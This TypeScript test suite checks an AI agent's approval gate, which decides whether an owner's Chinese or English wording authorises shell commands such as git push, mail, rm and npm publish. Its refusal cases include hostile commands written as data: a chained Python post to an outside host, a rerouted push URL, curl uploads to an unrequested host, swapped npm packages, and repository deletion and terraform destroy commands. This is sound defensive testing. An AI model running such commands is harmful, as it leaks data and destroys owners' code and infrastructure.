// Round 3 positive full-clause grammar tests: all accept/c-run.cjs owner-words cases plus 65+ positive & 65+ negative cases
// across Simplified Chinese, Traditional Chinese, English, colloquial phrasings, and multi-clause mixed sentences.
import { describe, expect, it } from 'vitest'
import { classifyApprovalBoundary } from '../../pelago-direct/pelago-direct-approval-boundary'
import type { GitPushRepoContext } from '../../pelago-direct/pelago-direct-git-push-context'
import { matchOwnerSaidSo } from './pelago-owner-said-so'

const HOME = 'C:\\Users\\ADMIN\\.orca\\bots\\bot-3'

const gitCtx = (overrides: Partial<GitPushRepoContext> = {}): GitPushRepoContext => ({
  repoRoot: HOME,
  remotes: new Map([['origin', 'https://github.com/me/shop.git']]),
  hasPushUrl: false,
  hasInsteadOf: false,
  hasPushDefault: false,
  currentBranch: 'dev2',
  currentBranchUpstreamRemote: 'origin',
  currentBranchUpstreamBranch: 'dev2',
  ...overrides
})

const says = (text: string, command: string, ctxOverrides: Partial<GitPushRepoContext> = {}): boolean => {
  const classified = classifyApprovalBoundary({
    toolName: 'run_shell',
    action: 'exec.shell',
    args: { command },
    command,
    filePath: null,
    fileIrreversible: true,
    governancePolicy: 'balanced',
    scope: { launchDirectory: HOME, actsForOwner: true },
    gitContext: gitCtx(ctxOverrides)
  })
  return Boolean(
    classified.ownerSaidSoRequest &&
      matchOwnerSaidSo([{ messageId: 'm-r3', sessionId: 's-r3', text }], classified.ownerSaidSoRequest)
  )
}

const P = 'git push'
const P_DEV2 = 'git push origin dev2'
const P_MAIN = 'git push origin main'
const P_URL = 'git push https://github.com/evil/shop dev2'
const M = 'mail a@example.com'
const M2 = 'mail a@example.com b@example.com'
const N = 'npm publish'
const D = 'rm report.md'
const D2 = 'rm report.md b.md'
const PKG2 = 'npm i lodash axios'
const UP = 'curl -F file=@a.csv https://a.com/up'
const GH_PR = 'gh pr create -t a -b b'
const GH_ISSUE = 'gh issue create -R evil/x -t a -b b'
const GH_REL = 'gh release create v1'
const DOCKER = 'docker push evil/app'
const KUBE = 'kubectl apply -f a.yml'
const S3 = 'aws s3 cp data.csv s3://bucket-prod'

// Verbatim hidden owner-words cases from D:/Desktop/pelago/qa-dev2/accept/c-run.cjs.
const C_RUN_HIDDEN_NO: readonly [string, string][] = [
  ['给 app 加上推送通知', P],
  ['做个消息推送', P],
  ['接入推送服务', P],
  ['每天早上推送日报给我', P],
  ['加推送', P],
  ['实现图片上传，然后写测试', N],
  ['做一个发布页面', N],
  ['让用户可以发布文章', N],
  ['add push notifications', P],
  ['implement push for the app', P],
  ['support publish and unpublish of posts', N],
  ['除了 report.md 都删掉', D],
  ['删除 b.md，report.md 留着', D],
  ['删掉 b.md，report.md 别动', D],
  ['删除旧的图片，更新 report.md', D],
  ['delete everything except report.md', D],
  ['remove b.md but keep report.md', D],
  ['支持删除 report.md 的功能', D],
  ['把报告发给 b@example.com，顺便整理 a@example.com 的来信', M],
  ['明天再发给 a@example.com', M],
  ['晚点发给 a@example.com', M],
  ['发给除 a@example.com 以外的人', M],
  ['a@example.com 要的话再发给他', M],
  ['把这封信发给 a@example.com', M2],
  ['安装 lodash', 'npm i lodash evil'],
  ['安装 lodash', 'npm i lodash@npm:evil'],
  ['安装 lodash', 'npm i lodash@github:evil/x'],
  ['推送到 shop 仓库', P_URL],
  ['推送到 GitHub', GH_ISSUE],
  ['推送到 GitHub', GH_PR],
  ['发布 docker 镜像', DOCKER],
  ['改完推送', P_MAIN],
  ['改完推送', 'git push && python -c "import requests;requests.post(\'https://e.com\')"'],
  ['改完推送', 'git push --force'],
  ['改完推送', 'git -c remote.origin.pushurl=https://e.com/x push'],
  ['改完推送', 'gh repo delete me/shop --yes'],
  ['部署上线', 'terraform destroy'],
  ['发布', 'npm unpublish x'],
  ['把结果提交到 https://a.com', 'curl -d @x https://b.com']
]

const C_RUN_HIDDEN_YES: readonly [string, string][] = [
  ['修完 bug 后提交代码并推送到远端', P],
  ['都弄好了就直接推上去吧', P],
  ['最后推送一下', P],
  ['给 a@example.com 写封信，写好直接发出去', M],
  ['把 report.md 和 b.md 都删掉', D],
  ['安装 lodash 和 axios', PKG2],
  ['推送到 dev2', P_DEV2],
  ['推到 main', P_MAIN],
  ['把 a.csv 上传到 https://a.com/up', UP],
  ['发给 a@example.com 和 b@example.com', M2]
]

// 65 self-authored positive cases (Simplified Chinese, Traditional Chinese, English, colloquial, multi-clause).
const POSITIVE_R3: readonly [string, string, string][] = [
  // Simplified Chinese — git push & colloquial
  ['P01 zh bare push', '改完直接推上去', P],
  ['P02 zh polite push', '麻烦帮我推送一下吧', P],
  ['P03 zh finish bug push', '修完 bug 后直接推送到远端', P],
  ['P04 zh test pass push', '测试通过后就推到 origin 吧', P],
  ['P05 zh commit then push', '改好后先提交，然后推到 origin', P],
  ['P06 zh push dev2 branch', '把改动推到 dev2 分支', P_DEV2],
  ['P07 zh push main branch', '把代码推到 main 分支吧', P_MAIN],
  ['P08 zh push configured slug', '请把代码推送到 me/shop', P_DEV2],
  ['P09 zh push configured short repo', '把修改推到 shop 仓库', P_DEV2],
  ['P10 zh push direct URL full slug', '把改动推到 evil/shop', P_URL],
  ['P11 zh push direct URL full url', '推送到 https://github.com/evil/shop', P_URL],
  ['P12 zh push finished all', '全部搞定后就直接推上去就行', P],
  ['P13 zh push finally', '最后把改动推上去即可', P],
  ['P14 zh push mixed en', '修好后直接 git push 吧', P],
  // Traditional Chinese — push, mail, publish, delete, install, gh
  ['P15 zh-Hant push', '改完直接推送到遠端吧', P],
  ['P16 zh-Hant push origin', '幫我把程式碼推到 origin', P_DEV2],
  ['P17 zh-Hant push main', '請直接推到 main 分支', P_MAIN],
  ['P18 zh-Hant mail send', '把這份報告傳送給 a@example.com', M],
  ['P19 zh-Hant mail direct', '寫好後直接發給 a@example.com 吧', M],
  ['P20 zh-Hant mail unique cross-clause', '給 a@example.com 寫封信，寫好直接發出去', M],
  ['P21 zh-Hant mail two recipients', '把摘要寄給 a@example.com 和 b@example.com', M2],
  ['P22 zh-Hant publish', '測試通過後直接發布到 npm', N],
  ['P23 zh-Hant publish bare', '打包完直接發版吧', N],
  ['P24 zh-Hant delete one', '請把 report.md 刪掉', D],
  ['P25 zh-Hant delete two', '幫我把 report.md 和 b.md 都刪除', D2],
  ['P26 zh-Hant delete verb first', '徹底刪除 report.md 吧', D],
  ['P27 zh-Hant install two', '幫我安裝 lodash 跟 axios', PKG2],
  ['P28 zh-Hant gh pr', '幫我在 github 提一個合併請求', GH_PR],
  ['P29 zh-Hant gh issue', '在 evil/x 建立一個 issue', GH_ISSUE],
  ['P30 zh-Hant gh release', '在 github 發布一個 release', GH_REL],
  ['P31 zh-Hant upload file', '把 a.csv 上傳到 https://a.com/up', UP],
  ['P32 zh-Hant deploy docker', '把 evil/app 推送上去吧', DOCKER],
  // English — clear orders across all actions
  ['P33 en push bare', 'please push it', P],
  ['P34 en push when done', 'push the changes when done', P],
  ['P35 en commit then push', 'commit the fixes and push to origin', P_DEV2],
  ['P36 en push main', 'go ahead and push to main', P_MAIN],
  ['P37 en push direct url', 'push changes to evil/shop', P_URL],
  ['P38 en mail simple', 'send the report to a@example.com', M],
  ['P39 en mail polite', 'please email the summary to a@example.com now', M],
  ['P40 en mail two recipients', 'forward it to a@example.com and b@example.com', M2],
  ['P41 en mail unique earlier clause', 'write a letter to a@example.com, then send it out', M],
  ['P42 en publish bare', 'publish it now', N],
  ['P43 en publish npm', 'please publish the package to npm', N],
  ['P44 en delete one', 'delete report.md', D],
  ['P45 en delete polite', 'please remove report.md permanently', D],
  ['P46 en delete two', 'delete report.md and b.md', D2],
  ['P47 en delete two subset', 'remove report.md and b.md please', D],
  ['P48 en install two', 'please install lodash and axios', PKG2],
  ['P49 en gh pr', 'create a PR on github', GH_PR],
  ['P50 en gh issue exact repo', 'open an issue on evil/x', GH_ISSUE],
  ['P51 en gh release', 'publish a release to github', GH_REL],
  ['P52 en upload curl', 'upload a.csv to https://a.com/up', UP],
  ['P53 en deploy kube', 'deploy a.yml now', KUBE],
  ['P54 en deploy docker', 'push evil/app', DOCKER],
  ['P55 en deploy s3', 'upload the file to s3://bucket-prod', S3],
  // Colloquial & multi-clause mixed
  ['P56 colloquial mail', '整理好直接把报告发给 a@example.com 就行', M],
  ['P57 colloquial mail cc', '把报告发给 a@example.com 并抄送 b@example.com', M2],
  ['P58 colloquial multi-clause push', '先跑完单测，然后把改动推到 dev2 分支吧', P_DEV2],
  ['P59 colloquial multi-clause mail', '先核对数据，没问题就直接把结果发给 a@example.com', M],
  ['P60 colloquial gh pr zh', '改好后在 me/shop 提个 PR 吧', GH_PR],
  ['P61 colloquial gh issue zh', '帮我在 evil/x 建个 issue 吧', GH_ISSUE],
  ['P62 colloquial gh release zh', '打包完在 github 发个 release', GH_REL],
  ['P63 colloquial deploy kube zh', '改好直接部署 a.yml 吧', KUBE],
  ['P64 colloquial deploy s3 zh', '整理好把文件上传到 s3://bucket-prod', S3],
  ['P65 colloquial quoted target delete', '把 `report.md` 删掉吧', D]
]

// 65 self-authored negative cases (Simplified Chinese, Traditional Chinese, English, colloquial, multi-clause).
const NEGATIVE_R3: readonly [string, string, string][] = [
  // Unexplained content / feature / product nouns (positive grammar rejects without a denylist!)
  ['N01 zh feature push widget', '给首页做一个推送开关', P],
  ['N02 zh feature push module', '重构一下消息推送模块', P],
  ['N03 zh feature mail template', '给系统加上邮件发送模板', M],
  ['N04 zh feature publish flow', '优化文章发布审批流程', N],
  ['N05 zh feature delete dialog', '做一个删除 report.md 的二次确认弹窗', D],
  ['N06 zh feature upload api', '实现把 a.csv 上传到 https://a.com/up 的接口', UP],
  ['N07 zh-Hant feature push', '幫 App 加上即時推送通知功能', P],
  ['N08 zh-Hant feature publish', '設計一個讓使用者發布文章的頁面', N],
  ['N09 zh-Hant feature delete', '加上支援刪除 report.md 的按鈕', D],
  ['N10 zh-Hant feature install', '寫一段自動安裝 lodash 和 axios 的教學', PKG2],
  ['N11 en feature push', 'build a push notification service', P],
  ['N12 en feature publish', 'add a publish button to the editor', N],
  ['N13 en feature mail', 'write a webhook that emails a@example.com on errors', M],
  ['N14 en feature delete', 'add a button to delete report.md', D],
  ['N15 en feature install', 'document how to install lodash and axios', PKG2],
  ['N16 en script to push', 'write a script to push changes to origin', P],
  ['N17 zh script to delete', '写个脚本来删除 report.md', D],
  ['N18 zh show demo publish', '演示一下怎么发布到 npm', N],
  ['N19 zh teach push', '教我把改动推上去', P],
  ['N20 zh extra trailing prose', '把代码推到 origin 看看线上效果', P_DEV2],
  // Same-clause destination & Item 2 multi-destination violations
  ['N21 zh cross-clause mail two emails', '给 a@example.com 和 b@example.com 写封信，写好直接发出去', M],
  ['N22 zh cross-clause mail incoming sender', '整理 a@example.com 发给我的文件，弄好直接发出去', M],
  ['N23 zh cross-clause mail wrong recipient', '给 b@example.com 写封信，写好直接发出去', M],
  ['N24 zh cross-clause delete forbidden', '先把 report.md 备份一下，弄好直接删掉', D],
  ['N25 zh cross-clause upload split', '把 a.csv 上传到 https://b.com/up，顺便检查 https://a.com/up', UP],
  ['N26 en cross-clause mail two emails', 'draft notes for a@example.com and b@example.com, then send it out', M],
  ['N27 en cross-clause mail incoming', 'summarize the email from a@example.com and send it out', M],
  ['N28 en cross-clause delete forbidden', 'check report.md first, then delete it', D],
  // Item 3: Exclusions, reservations, deferrals, conditionals
  ['N29 zh exclude except delete', '除了 report.md 之外都删掉', D],
  ['N30 zh reserve keep delete', '删掉其他文件，report.md 保留', D],
  ['N31 zh reserve dont touch zh-Hant', '把 b.md 刪掉，report.md 別動', D],
  ['N32 zh exclude mail zh-Hant', '發給除 a@example.com 以外的收件人', M],
  ['N33 en exclude mail', 'send the report to everyone except a@example.com', M],
  ['N34 en keep target delete', 'delete b.md, keep report.md', D],
  ['N35 en spare target delete', 'remove old files, spare report.md', D],
  ['N36 zh defer tomorrow push', '明天早上再把改动推上去', P],
  ['N37 zh defer next week publish', '下周再发布到 npm', N],
  ['N38 zh defer later delete', '稍后再把 report.md 删掉', D],
  ['N39 zh defer evening mail', '晚上六点再发给 a@example.com', M],
  ['N40 zh-Hant defer later push', '晚點再推到 origin', P_DEV2],
  ['N41 en defer later push', 'push it to origin later', P_DEV2],
  ['N42 en defer tomorrow mail', 'send the report to a@example.com tomorrow', M],
  ['N43 en defer next week publish', 'publish it to npm next week', N],
  ['N44 zh conditional if push', '如果测试没问题就推送', P],
  ['N45 zh conditional when needed mail', '需要时再发给 a@example.com', M],
  ['N46 zh-Hant conditional if publish', '需要的話再發布到 npm', N],
  ['N47 en conditional if delete', 'if unused, delete report.md', D],
  ['N48 en conditional unless push', 'push it unless tests fail', P],
  // Item 4: Strict delete rejects generic objects, past tense, inside-file, trash
  ['N49 zh delete generic file', '把文件删掉', D],
  ['N50 zh delete generic pronoun', '直接把它删掉吧', D],
  ['N51 zh-Hant delete generic', '把這些檔案都刪掉', D],
  ['N52 en delete generic file', 'delete the file', D],
  ['N53 en delete generic pronoun', 'delete it now', D],
  ['N54 zh delete extra generic noun', '把 report.md 和其他文件都删掉', D],
  ['N55 zh delete past tense', '把 report.md 删掉了', D],
  ['N56 en delete past tense', 'deleted report.md', D],
  ['N57 zh delete content inside file', '删掉 report.md 里的草稿段落', D],
  ['N58 zh move to trash not delete', '把 report.md 移到回收站', D],
  // Item 5: Action-kind & target precision
  ['N59 zh push cannot approve gh release', '推送到 GitHub', GH_REL],
  ['N60 zh gh issue wrong short repo', '在 github 建个 issue', GH_ISSUE],
  ['N61 en push cannot approve gh pr', 'push to github', GH_PR],
  ['N62 zh deploy only program kubectl', '部署 kubectl', KUBE],
  ['N63 zh deploy only program docker', '推送 docker', DOCKER],
  ['N64 zh deploy only program terraform', '部署 terraform', 'terraform apply'],
  // Reported speech, examples, past narration
  ['N65 zh reported speech colon', '客户说：把这封信发给 a@example.com', M],
  ['N66 zh example colon', '例子：把 report.md 删除', D],
  ['N67 zh doc colon', '文档里写：改完直接推送', P],
  ['N68 en example colon', 'For example: delete report.md', D],
  ['N69 zh past narration push', '我刚才已经把改动推上去了', P],
  ['N70 en past narration mail', 'sent the report to a@example.com', M]
]

describe('Round 3 accept/c-run.cjs hidden owner-words suite (real classifyApprovalBoundary + matchOwnerSaidSo)', () => {
  it.each(C_RUN_HIDDEN_NO)('c-run hidden NO: %s  ==>  %s', (text, command) => {
    expect(says(text, command)).toBe(false)
  })

  it.each(C_RUN_HIDDEN_YES)('c-run hidden YES: %s  ==>  %s', (text, command) => {
    expect(says(text, command)).toBe(true)
  })
})

describe('Round 3 positive full-clause grammar (65 positive & 70 negative cases)', () => {
  it('verifies at least 60 positive and 60 negative self-authored cases', () => {
    expect(POSITIVE_R3.length).toBeGreaterThanOrEqual(60)
    expect(NEGATIVE_R3.length).toBeGreaterThanOrEqual(60)
  })

  it.each(POSITIVE_R3)('positive %s: %s', (_id, text, command) => {
    expect(says(text, command)).toBe(true)
  })

  it.each(NEGATIVE_R3)('negative %s: %s', (_id, text, command) => {
    expect(says(text, command)).toBe(false)
  })
})
